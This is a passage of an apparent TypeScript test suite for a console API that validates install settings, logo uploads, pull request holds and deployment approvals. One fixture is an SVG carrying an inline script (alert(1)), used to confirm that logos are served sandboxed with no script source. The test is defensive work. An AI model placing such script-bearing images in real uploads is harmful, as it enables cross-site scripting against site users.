    for (const keepAwake of ['maybe', '', true, 1]) {
      const response = await patch({ operatorEmail: 'ops@example.test', keepAwake });
      expect(response.status, String(keepAwake)).toBe(400);
      expect(((await response.json()) as { error: string }).error).toBe('keepAwake is on or off');
    }
    expect(vi.mocked(settings.setSetting)).not.toHaveBeenCalled();
    expect(evaluateSoon).not.toHaveBeenCalled();
    expect(vi.mocked(audit)).not.toHaveBeenCalled();
  });

  it('is not looked at again for another setting', async () => {
    await patch({ operatorEmail: 'ops@example.test' });
    expect(evaluateSoon).not.toHaveBeenCalled();
  });
});

describe('the names a cloud host’s tasks may reach, written through PATCH /v1/install', () => {
  it('are refused, since they would reach the database and never the egress proxy, with no audit entry of their own', async () => {
    const response = await fetch(`${bridgeUrl}/v1/install`, {
      method: 'PATCH',
      headers: { 'content-type': 'application/json' },
      body: JSON.stringify({ egressExtraHosts: 'acme.example' }),
    });
    expect(response.status).toBe(400);
    expect(((await response.json()) as { error: string }).error).toContain('PUT /v1/egress/hosts');
    expect(vi.mocked(settings.setSetting)).not.toHaveBeenCalled();
  });
});

describe('the roles the install’s people hold, and PATCH /v1/install', () => {
  const patch = (body: Record<string, unknown>) =>
    fetch(`${bridgeUrl}/v1/install`, {
      method: 'PATCH',
      headers: { 'content-type': 'application/json', 'x-openadlc-identity': 'admin@exampleco.test' },
      body: JSON.stringify(body),
    });
  const ROLES = {
    roles: [
      { id: 'product', members: [] },
      { id: 'legal', members: ['grace', 'ada'] },
      { id: 'engineering', members: [] },
      { id: 'pr_3f9c2a1b', name: 'Finance', members: ['grace'] },
    ],
  };

  beforeEach(() => {
    vi.mocked(audit).mockClear();
    // The fields the install's answer reads, which this file's bridge has none of.
    Object.assign(apiDeps.config, { organization: 'exampleco', webhookSecret: '', gitHubClientId: '', automationBot: null, humans: [], publicUrl: '', operatorEmail: '' });
  });

  it('refuses them, which only PUT /v1/people-roles writes', async () => {
    const response = await patch({ personRoles: JSON.stringify(ROLES) });
    expect(response.status).toBe(400);
    expect(((await response.json()) as { error: string }).error).toBe('personRoles is written by PUT /v1/people-roles, which checks each role and its people');
    expect(vi.mocked(settings.setSetting)).not.toHaveBeenCalled();
  });

  it('turns Approves on for exactly the logins humans names, each resolved on GitHub, and leaves roles alone', async () => {
    stored.settings = { personRoles: JSON.stringify(ROLES) };
    resolveHumanIdsWith(async (login) => ({ ada: 11, grace: 12 })[login] ?? false);
    try {
      expect((await patch({ humans: 'ada, grace' })).status).toBe(200);
      expect(people.setApprovers).toHaveBeenCalledWith(
        [
          { login: 'ada', id: 11 },
          { login: 'grace', id: 12 },
        ],
        'admin@exampleco.test',
      );
      // Not a settings row any more, and roles no longer depend on Approves.
      expect(stored.settings.humans).toBeUndefined();
      expect(JSON.parse(stored.settings.personRoles!)).toEqual(ROLES);

      const unknown = await patch({ humans: 'ada, nobodyhere' });
      expect(unknown.status).toBe(400);
      expect(((await unknown.json()) as { error: string }).error).toContain('GitHub has no account @nobodyhere');
    } finally {
      resolveHumanIdsWith(null);
    }
  });
});

describe('the webhook’s address, written through PATCH /v1/install', () => {
  const patch = (body: Record<string, string>) =>
    fetch(`${bridgeUrl}/v1/install`, {
      method: 'PATCH',
      headers: { 'content-type': 'application/json' },
      body: JSON.stringify(body),
    });

  it('refuses who made it, which only the webhook step writes', async () => {
    // `tunnel` written here beside a person's own quick tunnel had the next
    // start replace it; `address` beside the bridge's, never raise it again.
    for (const webhookMode of ['tunnel', 'address', '']) {
      const response = await patch({ webhookMode });
      expect(response.status, webhookMode).toBe(400);
      expect(((await response.json()) as { error: string }).error).toContain('POST /v1/webhook/configure');
    }
    expect(vi.mocked(settings.setSetting)).not.toHaveBeenCalled();
    expect(vi.mocked(settings.setSettings)).not.toHaveBeenCalled();
  });

  it('is stored as one a person gave, so the mode of the address before is never left beside it', async () => {
    stored.settings = { publicUrl: 'https://calm-badger-42.trycloudflare.com', webhookMode: 'tunnel' };

    await patch({ publicUrl: ' https://persons-own-1.trycloudflare.com ' });
    expect(stored.settings).toEqual({ publicUrl: 'https://persons-own-1.trycloudflare.com', webhookMode: 'address' });

    // Cleared with it, as a take-down clears the two.
    await patch({ publicUrl: '' });
    expect(stored.settings).toEqual({});
  });
});

describe('the appPrivateKey, written through PATCH /v1/install', () => {
  const KEY = '-----BEGIN RSA PRIVATE KEY-----\nzzz-old-zzz\n-----END RSA PRIVATE KEY-----';
  let secrets: Map<string, string>;

  beforeEach(async () => {
    const { setSecretStore } = await import('@openadlc/github');
    secrets = new Map([['github-app-private-key', KEY]]);
    setSecretStore({
      get: async (ref) => secrets.get(ref) ?? null,
      set: async (ref, value) => void secrets.set(ref, value),
      delete: async (ref) => void secrets.delete(ref),
      list: async () => [...secrets.keys()],
    });
  });

  const patch = (appPrivateKey: string) =>
    fetch(`${bridgeUrl}/v1/install`, {
      method: 'PATCH',
      headers: { 'content-type': 'application/json' },
      body: JSON.stringify({ appPrivateKey }),
    });

  it('refuses an empty or blank one and keeps the stored key, since GitHub never shows it again', async () => {
    for (const blank of ['', ' ', ' \n', '\t\n ']) {
      const response = await patch(blank);
      expect(response.status, JSON.stringify(blank)).toBe(400);
      expect(((await response.json()) as { error: string }).error).toContain('paste the PEM private key');
    }
    expect(secrets.get('github-app-private-key')).toBe(KEY);
  });

  it('still stores a PEM', async () => {
    const next = '-----BEGIN RSA PRIVATE KEY-----\nzzz-new-zzz\n-----END RSA PRIVATE KEY-----';
    // The answer is read from the effective config, which this test's bridge
    // has none of; what matters is the store.
    await patch(`${next}\n`);
    expect(secrets.get('github-app-private-key')).toBe(next);
  });
});

describe('the organization, written through PATCH /v1/install', () => {
  const patch = (organization: string) =>
    fetch(`${bridgeUrl}/v1/install`, {
      method: 'PATCH',
      headers: { 'content-type': 'application/json' },
      body: JSON.stringify({ organization }),
    });

  afterEach(() => {
    delete stored.settings.organization;
  });

  it('is stored without the @ the console’s lookup ignores', async () => {
    await patch(' @acme ');
    expect(vi.mocked(settings.setSetting)).toHaveBeenCalledWith('organization', 'acme', expect.anything());
    expect(stored.settings.organization).toBe('acme');
  });

  it('keeps an Enterprise Managed User’s _, and an empty value still clears it', async () => {
    await patch('acme_emu');
    expect(stored.settings.organization).toBe('acme_emu');
    await patch('');
    expect(stored.settings.organization).toBeUndefined();
  });

  it('refuses what cannot be a GitHub login, and says what one looks like', async () => {
    for (const organization of ['acme/repo', 'acme labs', 'acme@labs']) {
      const response = await patch(organization);
      expect(response.status, organization).toBe(400);
      expect(((await response.json()) as { error: string }).error).toContain('is not a GitHub login');
    }
    expect(vi.mocked(settings.setSetting)).not.toHaveBeenCalled();
  });
});

describe('the console’s name and logo', () => {
  const PNG = Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a, 0, 0, 0, 13]);
  const SVG = Buffer.from('<svg xmlns="http://www.w3.org/2000/svg"><script>alert(1)</script></svg>');
  const dataUrl = (type: string, bytes: Buffer) => `data:${type};base64,${bytes.toString('base64')}`;
  const patch = (body: Record<string, unknown>) =>
    fetch(`${bridgeUrl}/v1/install`, {
      method: 'PATCH',
      headers: { 'content-type': 'application/json' },
      body: JSON.stringify(body),
    });
  const brand = async () => (await fetch(`${bridgeUrl}/v1/brand`)).json() as Promise<{ name: string | null; logo: { mediaType: string; version: string } | null }>;

  beforeEach(() => {
    vi.mocked(audit).mockClear();
  });

  it('stores a name trimmed and a logo as checked, audits the keys and never the values, and clears each with an empty value', async () => {
    expect(await brand()).toEqual({ name: null, logo: null });

    // The answer is read from the effective config, which this test's bridge
    // has none of; what matters is the store.
    await patch({ consoleName: '  Acme Legal  ', consoleLogo: dataUrl('image/png', PNG) });
    expect(stored.settings.consoleName).toBe('Acme Legal');
    expect(stored.settings.consoleLogo).toBe(dataUrl('image/png', PNG));
    const entry = vi.mocked(audit).mock.calls.find(([one]) => (one as { action: string }).action === 'install.configured')?.[0] as { payload: unknown };
    expect(entry.payload).toEqual({ keys: ['consoleName', 'consoleLogo'] });
    expect(JSON.stringify(entry)).not.toContain('Acme Legal');

    const first = await brand();
    expect(first).toMatchObject({ name: 'Acme Legal', logo: { mediaType: 'image/png' } });
    expect(first.logo?.version).toMatch(/^[0-9a-f]{12}$/);

    await patch({ consoleLogo: dataUrl('image/svg+xml', SVG) });
    const second = await brand();
    expect(second.logo).toMatchObject({ mediaType: 'image/svg+xml' });
    expect(second.logo?.version).not.toBe(first.logo?.version);

    await patch({ consoleName: '', consoleLogo: '' });
    expect(stored.settings).toEqual({});
    expect(await brand()).toEqual({ name: null, logo: null });
  });

  it('refuses a name or a logo that does not check, and writes nothing else in the request', async () => {
    stored.settings = { consoleName: 'Acme' };
    for (const body of [
      { operatorEmail: 'ops@example.test', consoleName: 'a'.repeat(41) },
      { operatorEmail: 'ops@example.test', consoleName: '   ' },
      { operatorEmail: 'ops@example.test', consoleLogo: dataUrl('image/png', Buffer.from('just some text')) },
      { operatorEmail: 'ops@example.test', consoleLogo: dataUrl('image/gif', Buffer.from('GIF89a')) },
      { consoleLogo: 42 },
    ]) {
      const response = await patch(body);
      expect(response.status, JSON.stringify(body).slice(0, 80)).toBe(400);
    }
    const refused = await patch({ consoleLogo: dataUrl('image/png', Buffer.concat([PNG, Buffer.alloc(300 * 1024)])) });
    expect(((await refused.json()) as { error: string }).error).toContain('PNG, JPG, SVG or WebP image of at most 256 KB');
    expect(vi.mocked(settings.setSetting)).not.toHaveBeenCalled();
    expect(stored.settings).toEqual({ consoleName: 'Acme' });
  });

  it('serves the logo as the type it was checked to be, never sniffed, and sandboxed with no script source', async () => {
    expect((await fetch(`${bridgeUrl}/v1/brand/logo`)).status).toBe(404);

    stored.settings.consoleLogo = dataUrl('image/svg+xml', SVG);
    const response = await fetch(`${bridgeUrl}/v1/brand/logo`);
    expect(response.status).toBe(200);
    expect(response.headers.get('content-type')).toBe('image/svg+xml');
    expect(response.headers.get('x-content-type-options')).toBe('nosniff');
    const policy = response.headers.get('content-security-policy') ?? '';
    expect(policy).toContain('sandbox');
    expect(policy).toContain("default-src 'none'");
    expect(policy).not.toContain('script-src');
    expect(policy).not.toContain('allow-scripts');
    expect(Buffer.from(await response.arrayBuffer())).toEqual(SVG);
  });
});

describe('the pause, where it is not the pause’s own route', () => {
  it('cannot be written through PATCH /v1/install, which would skip the gate and the audit', async () => {
    const response = await fetch(`${bridgeUrl}/v1/install`, {
      method: 'PATCH',
      headers: { 'content-type': 'application/json' },
      body: JSON.stringify({ workPaused: JSON.stringify({ by: 'janedoe', at: '2026-09-29T10:00:00.000Z' }) }),
    });
    expect(response.status).toBe(400);
    expect(((await response.json()) as { error: string }).error).toContain('/v1/work/pause');
    expect(vi.mocked(settings.setSetting)).not.toHaveBeenCalled();
  });

  it('nor can a repository’s pause', async () => {
    const response = await fetch(`${bridgeUrl}/v1/install`, {
      method: 'PATCH',
      headers: { 'content-type': 'application/json' },
      body: JSON.stringify({ workPausedRepos: '{}' }),
    });
    expect(response.status).toBe(400);
    expect(vi.mocked(settings.setSetting)).not.toHaveBeenCalled();
  });

  it('nor a seat’s pause, an item’s hold or the unowned issues, which would skip their audit and their resume', async () => {
    for (const [key, route] of [
      ['workPausedSeats', '/v1/crew/<bot>/resume'],
      // A review seat's switch skips the seat check and the person check.
      ['reviewSeatsOff', '/v1/review-seats/<seat>'],
      ['heldItems', '/v1/items/<subject>/resume'],
      ['unownedIssues', '/v1/repos/<repo>/unowned/intake'],
    ] as const) {
      const response = await fetch(`${bridgeUrl}/v1/install`, {
        method: 'PATCH',
        headers: { 'content-type': 'application/json' },
        body: JSON.stringify({ [key]: '' }),
      });
      expect(response.status, key).toBe(400);
      expect(((await response.json()) as { error: string }).error).toContain(route);
    }
    expect(vi.mocked(settings.setSetting)).not.toHaveBeenCalled();
  });

  it('stops a triage from starting again while work is paused', async () => {
    const { registerConsoleApi } = await import('./api.js');
    const { Router } = await import('./router.js');
    const { DispatchGate } = await import('./dispatch-gate.js');
    const gate = new DispatchGate();
    gate.pauseWork('work is paused, by janedoe since 2026-09-29T10:00:00.000Z; resume it in Settings → Pause work');
    const router = new Router();
    registerConsoleApi(router, {
      config: {} as never,
      hostd: {} as never,
      actors: {} as never,
      invitations: {} as never,
      automation: {} as never,
      gates: {} as never,
      taskService: { assertReady, open } as never,
      threadStream: { subscribe: () => () => undefined, watching: 0 } as never,
      onboarding: {} as never,
      webhookSetup: {} as never,
      repoSetup: {} as never,
      dispatchGate: gate,
    });
    const server = createServer((request, response) => void router.handle(request, response));
    await new Promise<void>((resolve) => server.listen(0, '127.0.0.1', resolve));
    try {
      const response = await fetch(`http://127.0.0.1:${(server.address() as AddressInfo).port}/v1/requests/req-1/triage`, { method: 'POST' });
      expect(response.status).toBe(409);
      expect(((await response.json()) as { error: string }).error).toMatch(/^nothing new starts: work is paused/);
      expect(open).not.toHaveBeenCalled();
    } finally {
      await new Promise<void>((resolve) => server.close(() => resolve()));
    }
  });
});

describe('whether setup is complete, as the board asks it', () => {
  it('answers from the walkthrough’s cheap check, and never builds the walkthrough', async () => {
    const { registerConsoleApi } = await import('./api.js');
    const { Router } = await import('./router.js');
    const complete = vi.fn(async () => true);
    const view = vi.fn(async () => ({ complete: false }));
    const router = new Router();
    registerConsoleApi(router, {
      config: {} as never,
      hostd: {} as never,
      actors: {} as never,
      invitations: {} as never,
      automation: {} as never,
      gates: {} as never,
      taskService: {} as never,
      threadStream: { subscribe: () => () => undefined, watching: 0 } as never,
      onboarding: { complete, view } as never,
      webhookSetup: {} as never,
      repoSetup: {} as never,
    });
    const server = createServer((request, response) => void router.handle(request, response));
    await new Promise<void>((resolve) => server.listen(0, '127.0.0.1', resolve));
    try {
      const base = `http://127.0.0.1:${(server.address() as AddressInfo).port}`;
      const response = await fetch(`${base}/v1/onboarding/complete`);
      expect(response.status).toBe(200);
      expect(await response.json()).toEqual({ complete: true });
      expect(view).not.toHaveBeenCalled();
      // The walkthrough page itself is as it was.
      expect(await (await fetch(`${base}/v1/onboarding?email=op%40example.com`)).json()).toEqual({ complete: false });
      expect(view).toHaveBeenCalledWith('op@example.com');
    } finally {
      await new Promise<void>((resolve) => server.close(() => resolve()));
    }
  });
});

describe('holding a pull request an unsigned post was on', () => {
  let server: Server;
  let url: string;
  const labelled: [string, number][] = [];

  beforeEach(async () => {
    const { registerConsoleApi } = await import('./api.js');
    const { Router } = await import('./router.js');
    const { HostdClient } = await import('./hostd-client.js');
    labelled.length = 0;
    vi.mocked(audit).mockClear();
    vi.mocked(repos.getRepoByName).mockImplementation((async (name: string) => (name === 'openadlc-testbed' ? { id: 'repo-1', name, fullName: 'janedoe/openadlc-testbed' } : null)) as never);
    vi.mocked(repos.listRepos).mockImplementation((async () => [{ id: 'repo-1', name: 'openadlc-testbed', fullName: 'janedoe/openadlc-testbed' }]) as never);
    const router = new Router();
    registerConsoleApi(router, {
      config: { automationBot: 'janedoe-openadlc-flow' } as never,
      hostd: new HostdClient('http://127.0.0.1:1', 'secret'),
      actors: {} as never,
      invitations: {} as never,
      automation: {
        holdPull: async (repo: string, n: number) => (labelled.push([repo, n]), { autoMergeOff: true, gate: { state: 'pending', description: 'held' } }),
      } as never,
      gates: {} as never,
      taskService: {} as never,
      threadStream: { subscribe: () => () => undefined, watching: 0 } as never,
      onboarding: {} as never,
      webhookSetup: {} as never,
      repoSetup: {} as never,
    });
    server = createServer((request, response) => void router.handle(request, response));
    await new Promise<void>((resolve) => server.listen(0, '127.0.0.1', resolve));
    url = `http://127.0.0.1:${(server.address() as AddressInfo).port}`;
  });

  afterEach(async () => {
    await new Promise<void>((resolve) => server.close(() => resolve()));
  });

  it('labels it needs-human, which holds the merge line, and audits who held it', async () => {
    const response = await fetch(`${url}/v1/repos/openadlc-testbed/pulls/31/hold`, { method: 'POST' });
    expect(response.status).toBe(200);
    expect(labelled).toEqual([['janedoe/openadlc-testbed', 31]]);
    expect(await response.json()).toEqual({ held: 'janedoe/openadlc-testbed#31', autoMergeOff: true, gate: 'pending' });
    expect(vi.mocked(audit)).toHaveBeenCalledWith(
      expect.objectContaining({ action: 'pull.held', target: 'janedoe/openadlc-testbed#31', payload: expect.objectContaining({ autoMergeOff: true, gate: 'pending' }) }),
    );
  });

  it('finds the repository by its full name, as the card sends it', async () => {
    const response = await fetch(`${url}/v1/repos/${encodeURIComponent('janedoe/openadlc-testbed')}/pulls/31/hold`, { method: 'POST' });
    expect(response.status).toBe(200);
    expect(labelled).toEqual([['janedoe/openadlc-testbed', 31]]);
  });

  it('refuses a repository OpenADLC does not work in, and a number that is not one', async () => {
    expect((await fetch(`${url}/v1/repos/elsewhere/pulls/31/hold`, { method: 'POST' })).status).toBe(404);
    expect((await fetch(`${url}/v1/repos/openadlc-testbed/pulls/abc/hold`, { method: 'POST' })).status).toBe(400);
    expect(labelled).toEqual([]);
  });
});

describe('accepting invitations a person pasted', () => {
  let server: Server;
  let url: string;
  const accepted: unknown[] = [];

  beforeEach(async () => {
    const { registerConsoleApi } = await import('./api.js');
    const { Router } = await import('./router.js');
    const { HostdClient } = await import('./hostd-client.js');
    accepted.length = 0;
    vi.mocked(audit).mockClear();
    const router = new Router();
    registerConsoleApi(router, {
      config: { automationBot: 'janedoe-openadlc-flow' } as never,
      hostd: new HostdClient('http://127.0.0.1:1', 'secret'),
      actors: {} as never,
      invitations: {
        accept: async (pending: { id: number; invitee: string }[]) => {
          accepted.push(...pending);
          return pending.map((one) => ({ bot: one.invitee, invitee: one.invitee, id: one.id, outcome: { action: 'accepted' } }));
        },
      } as never,
      automation: {} as never,
      gates: {} as never,
      taskService: {} as never,
      threadStream: { subscribe: () => () => undefined, watching: 0 } as never,
      onboarding: {} as never,
      webhookSetup: {} as never,
      repoSetup: {} as never,
    });
    server = createServer((request, response) => void router.handle(request, response));
    await new Promise<void>((resolve) => server.listen(0, '127.0.0.1', resolve));
    url = `http://127.0.0.1:${(server.address() as AddressInfo).port}`;
  });

  afterEach(async () => {
    await new Promise<void>((resolve) => server.close(() => resolve()));
  });

  it('takes one gh output per repository pasted together, and audits each invitation’s own repository', async () => {
    const one = JSON.stringify([{ id: 1, invitee: { login: 'openadlc-atlas' }, repository: { full_name: 'janedoe/api' } }]);
    const two = JSON.stringify([{ id: 2, invitee: { login: 'openadlc-vega' }, repository: { full_name: 'janedoe/site' } }]);
    const response = await fetch(`${url}/v1/invitations/accept`, {
      method: 'POST',
      headers: { 'content-type': 'application/json' },
      body: JSON.stringify({ json: `${one}\n${two}`, repo: 'janedoe/api' }),
    });
    // Two outputs were not JSON to one parse, and the answer was "nothing to accept".
    expect(response.status).toBe(200);
    expect(accepted).toHaveLength(2);
    expect(vi.mocked(audit)).toHaveBeenCalledWith(
      expect.objectContaining({
        action: 'invitations.accepted',
        payload: {
          results: [
            { bot: 'openadlc-atlas', action: 'accepted', repository: 'janedoe/api' },
            { bot: 'openadlc-vega', action: 'accepted', repository: 'janedoe/site' },
          ],
        },
      }),
    );
  });
});

describe('applying a repository’s rules again', () => {
  let server: Server;
  let url: string;
  const applyRules = vi.fn(async () => [{ name: 'environment testing', action: 'created', detail: '' }]);
  const runSoon = vi.fn();

  beforeEach(async () => {
    const { registerConsoleApi } = await import('./api.js');
    const { Router } = await import('./router.js');
    const { HostdClient } = await import('./hostd-client.js');
    applyRules.mockClear();
    runSoon.mockClear();
    vi.mocked(audit).mockClear();
    const router = new Router();
    registerConsoleApi(router, {
      config: {} as never,
      hostd: new HostdClient('http://127.0.0.1:1', 'secret'),
      actors: {} as never,
      invitations: {} as never,
      automation: {} as never,
      gates: {} as never,
      taskService: {} as never,
      threadStream: { subscribe: () => () => undefined, watching: 0 } as never,
      onboarding: {} as never,
      webhookSetup: {} as never,
      repoSetup: { applyRules } as never,
      health: { runSoon } as never,
    });
    server = createServer((request, response) => void router.handle(request, response));
    await new Promise<void>((resolve) => server.listen(0, '127.0.0.1', resolve));
    url = `http://127.0.0.1:${(server.address() as AddressInfo).port}`;
  });

  afterEach(async () => {
    await new Promise<void>((resolve) => server.close(() => resolve()));
  });

  const post = (body: unknown) =>
    fetch(`${url}/v1/repo-setup/rules`, { method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify(body) });

  it('forgets what the plan refused, and says who asked', async () => {
    const response = await post({ repo: 'exampleco/app', force: true });

    expect(response.status).toBe(200);
    expect(applyRules).toHaveBeenCalledWith('exampleco/app', { force: true });
    expect(vi.mocked(audit)).toHaveBeenCalledWith(expect.objectContaining({ action: 'repo.plan_limits_cleared', target: 'exampleco/app' }));
  });

  it('keeps it on an ordinary apply', async () => {
    await post({ repo: 'exampleco/app' });

    expect(applyRules).toHaveBeenCalledWith('exampleco/app', { force: false });
    expect(vi.mocked(audit)).not.toHaveBeenCalledWith(expect.objectContaining({ action: 'repo.plan_limits_cleared' }));
  });

  it('checks the repository’s files again at once, so a card about a file it just fixed goes', async () => {
    // AGENTS.md naming the template's @owner stayed a card for half an hour
    // after the step had written the approvers in.
    await post({ repo: 'exampleco/app' });
    expect(runSoon).toHaveBeenCalledWith(expect.arrayContaining(['repo-config']));
  });
});

describe('choosing how a repository’s production ships', () => {
  let server: Server;
  let url: string;
  const forget = vi.fn();
  const accountType = vi.fn();

  beforeEach(async () => {
    const { registerConsoleApi } = await import('./api.js');
    const { Router } = await import('./router.js');
    const { HostdClient } = await import('./hostd-client.js');
    forget.mockClear();
    accountType.mockReset().mockResolvedValue('Organization');
    vi.mocked(audit).mockClear();
    vi.mocked(repos.setProductionChoice).mockClear();
    vi.mocked(repos.listRepos).mockResolvedValue([{ id: 'repo-1', name: 'app', fullName: 'exampleco/app' }] as never);
    vi.mocked(bots.listBots).mockResolvedValue([...DEFAULT_CREW, { id: 'bot-lead', name: 'sydney', role: 'review_lead', githubLogin: 'openadlc-sydney' }] as never);
    const router = new Router();
    registerConsoleApi(router, {
      config: { organization: 'exampleco', gitHubClientId: '', webhookSecret: '', humans: [] } as never,
      hostd: new HostdClient('http://127.0.0.1:1', 'secret'),
      actors: {} as never,
      invitations: {} as never,
      automation: {} as never,
      gates: {} as never,
      taskService: {} as never,
      threadStream: { subscribe: () => () => undefined, watching: 0 } as never,
      onboarding: {} as never,
      webhookSetup: {} as never,
      repoSetup: {} as never,
      delivery: { get: vi.fn(), forget } as never,
      appReach: { accountType } as never,
    });
    server = createServer((request, response) => void router.handle(request, response));
    await new Promise<void>((resolve) => server.listen(0, '127.0.0.1', resolve));
    url = `http://127.0.0.1:${(server.address() as AddressInfo).port}`;
  });

  afterEach(async () => {
    vi.mocked(repos.listRepos).mockResolvedValue([{ id: 'repo-1', name: 'openadlc-testbed' }] as never);
    vi.mocked(bots.listBots).mockResolvedValue(DEFAULT_CREW as never);
    await new Promise<void>((resolve) => server.close(() => resolve()));
  });

  const post = (body: unknown) =>
    fetch(`${url}/v1/repo-setup/production`, { method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify(body) });
  const said = async (response: Response) => ((await response.json()) as { error?: string }).error ?? '';

  it('records automatic with its soak, forgets the cached rules, and audits it', async () => {
    const response = await post({ repo: 'exampleco/app', approval: 'auto', soakMinutes: 45 });
    expect(response.status).toBe(200);
    expect(repos.setProductionChoice).toHaveBeenCalledWith('repo-1', { approval: 'auto', soakMinutes: 45, reviewers: [] });
    expect(forget).toHaveBeenCalledWith('exampleco/app');
    expect(vi.mocked(audit)).toHaveBeenCalledWith(expect.objectContaining({ action: 'repo.production_choice', target: 'exampleco/app' }));
  });

  it('records the people who approve, by login', async () => {
    expect((await post({ repo: 'exampleco/app', approval: 'reviewers', reviewers: ['@janedoe', 'janedoe'] })).status).toBe(200);
    expect(repos.setProductionChoice).toHaveBeenCalledWith('repo-1', { approval: 'reviewers', soakMinutes: 0, reviewers: ['janedoe'] });
  });

  it('refuses reviewers with nobody named, a crew account or the organization, saying what to do', async () => {
    const nobody = await post({ repo: 'exampleco/app', approval: 'reviewers', reviewers: [] });
    expect(nobody.status).toBe(400);
    expect(await said(nobody)).toContain('name at least one person');

    const bot = await post({ repo: 'exampleco/app', approval: 'reviewers', reviewers: ['openadlc-sydney'] });
    expect(bot.status).toBe(400);
    expect(await said(bot)).toContain('a bot never approves a deploy');

    const org = await post({ repo: 'exampleco/app', approval: 'reviewers', reviewers: ['exampleco'] });
    expect(org.status).toBe(400);
    expect(await said(org)).toContain('is the organization');

    expect(repos.setProductionChoice).not.toHaveBeenCalled();
  });

  it('accepts the owner when the owner is a person’s account', async () => {
    // Step 11 of the walkthrough posts this body, the owner's login prefilled.
    accountType.mockResolvedValue('User');
    const response = await post({ repo: 'exampleco/app', approval: 'reviewers', reviewers: ['exampleco'] });
    expect(response.status).toBe(200);
    expect(accountType).toHaveBeenCalledWith('exampleco');
    expect(repos.setProductionChoice).toHaveBeenCalledWith('repo-1', { approval: 'reviewers', soakMinutes: 0, reviewers: ['exampleco'] });
  });

  it('refuses the owner when GitHub says it is an organization, with today’s message', async () => {
    accountType.mockResolvedValue('Organization');
    const response = await post({ repo: 'exampleco/app', approval: 'reviewers', reviewers: ['ExampleCo'] });
    expect(response.status).toBe(400);
    expect(await said(response)).toBe('@ExampleCo is the organization, which cannot review a deployment. Name a person in it');
    expect(repos.setProductionChoice).not.toHaveBeenCalled();
  });

  it('does not refuse the owner on the organization ground when its type cannot be read', async () => {
    accountType.mockResolvedValue(null);
    expect((await post({ repo: 'exampleco/app', approval: 'reviewers', reviewers: ['exampleco'] })).status).toBe(200);
    accountType.mockRejectedValue(new Error('GitHub is down'));
    expect((await post({ repo: 'exampleco/app', approval: 'reviewers', reviewers: ['exampleco'] })).status).toBe(200);
    expect(repos.setProductionChoice).toHaveBeenCalledTimes(2);
    expect(repos.setProductionChoice).toHaveBeenLastCalledWith('repo-1', { approval: 'reviewers', soakMinutes: 0, reviewers: ['exampleco'] });
  });

  it('refuses a crew account before asking GitHub, and asks nothing for a person who is not the owner', async () => {
    accountType.mockResolvedValue('User');
    const bot = await post({ repo: 'exampleco/app', approval: 'reviewers', reviewers: ['openadlc-sydney'] });
    expect(bot.status).toBe(400);
    expect(await said(bot)).toContain('a bot never approves a deploy');
    expect(accountType).not.toHaveBeenCalled();

    expect((await post({ repo: 'exampleco/app', approval: 'reviewers', reviewers: ['janedoe'] })).status).toBe(200);
    expect(accountType).not.toHaveBeenCalled();
  });

  it('refuses a soak out of range, an approval it does not know, and a repository OpenADLC does not work in', async () => {
    expect((await post({ repo: 'exampleco/app', approval: 'auto', soakMinutes: 50_000 })).status).toBe(400);
    expect((await post({ repo: 'exampleco/app', approval: 'maybe' })).status).toBe(400);
    expect((await post({ repo: 'exampleco/elsewhere', approval: 'auto' })).status).toBe(404);
  });
});

describe('a crew member’s color, from Settings → Appearance', () => {
  const BUILDER = { id: 'bot-1', name: 'openadlc-atlas-janedoe', slot: 'builder', role: 'implement', color: null };
  const patch = (body: unknown, bot = 'openadlc-atlas-janedoe') =>
    fetch(`${bridgeUrl}/v1/crew/${bot}`, {
      method: 'PATCH',
      headers: { 'content-type': 'application/json' },
      body: JSON.stringify(body),
    });

  beforeEach(() => {
    vi.mocked(bots.getBotByName).mockImplementation(async (name: string) => (name === BUILDER.name ? (BUILDER as never) : null));
    vi.mocked(bots.setAppearance).mockReset().mockImplementation(async (_id: string, change: Record<string, unknown>) => ({ ...BUILDER, ...change }) as never);
    vi.mocked(audit).mockClear();
  });

  afterEach(() => {
    vi.mocked(bots.getBotByName).mockReset().mockResolvedValue(null);
  });

  it('stores a name from the palette, and audits who changed it from what', async () => {
    const response = await patch({ color: 'rose' });
    expect(response.status).toBe(200);
    expect(((await response.json()) as { bot: { color: string } }).bot.color).toBe('rose');
    expect(vi.mocked(bots.setAppearance)).toHaveBeenCalledWith('bot-1', { color: 'rose' });
    expect(vi.mocked(audit)).toHaveBeenCalledWith(
      expect.objectContaining({ action: 'bot.color_changed', target: 'openadlc-atlas-janedoe', payload: { color: 'rose', previous: null } }),
    );
  });

  it('goes back to the role’s tint with null', async () => {
    const response = await patch({ color: null });
    expect(response.status).toBe(200);
    expect(vi.mocked(bots.setAppearance)).toHaveBeenCalledWith('bot-1', { color: null });
  });

  it('refuses a color that is not in the palette, and a body that names none, storing nothing', async () => {
    for (const body of [{ color: 'chartreuse' }, { color: '#ff0000' }, { color: 3 }, {}, ['rose']]) {
      const response = await patch(body);
      expect(response.status, JSON.stringify(body)).toBe(400);
    }
    const refused = await patch({ color: 'chartreuse' });
    expect(((await refused.json()) as { error: string }).error).toContain('sand, blue, mint, violet, rose, sky, olive, green');
    expect(vi.mocked(bots.setAppearance)).not.toHaveBeenCalled();
    expect(vi.mocked(audit)).not.toHaveBeenCalled();
  });

  it('says which bot it does not know', async () => {
    const response = await patch({ color: 'rose' }, 'nobody');
    expect(response.status).toBe(404);
    expect(vi.mocked(bots.setAppearance)).not.toHaveBeenCalled();
  });
});

describe('how many tasks a seat runs at once, from Crew', () => {
  const BUILDER = { id: 'bot-1', name: 'openadlc-atlas-janedoe', slot: 'builder', role: 'implement', maxTasks: 1 };
  const patch = (body: unknown, bot = 'openadlc-atlas-janedoe') =>
    fetch(`${bridgeUrl}/v1/crew/${bot}/tasks-at-once`, { method: 'PATCH', headers: { 'content-type': 'application/json' }, body: JSON.stringify(body) });

  beforeEach(() => {
    vi.mocked(bots.getBotByName).mockImplementation(async (name: string) => (name === BUILDER.name ? (BUILDER as never) : null));
    vi.mocked(bots.setMaxTasks).mockReset().mockImplementation(async (_id: string, maxTasks: number) => ({ ...BUILDER, maxTasks }) as never);
    vi.mocked(audit).mockClear();
  });

  afterEach(() => {
    vi.mocked(bots.getBotByName).mockReset().mockResolvedValue(null);
  });

  it('stores the number, and audits who changed it from what', async () => {
    const response = await patch({ maxTasks: 3 });

    expect(response.status).toBe(200);
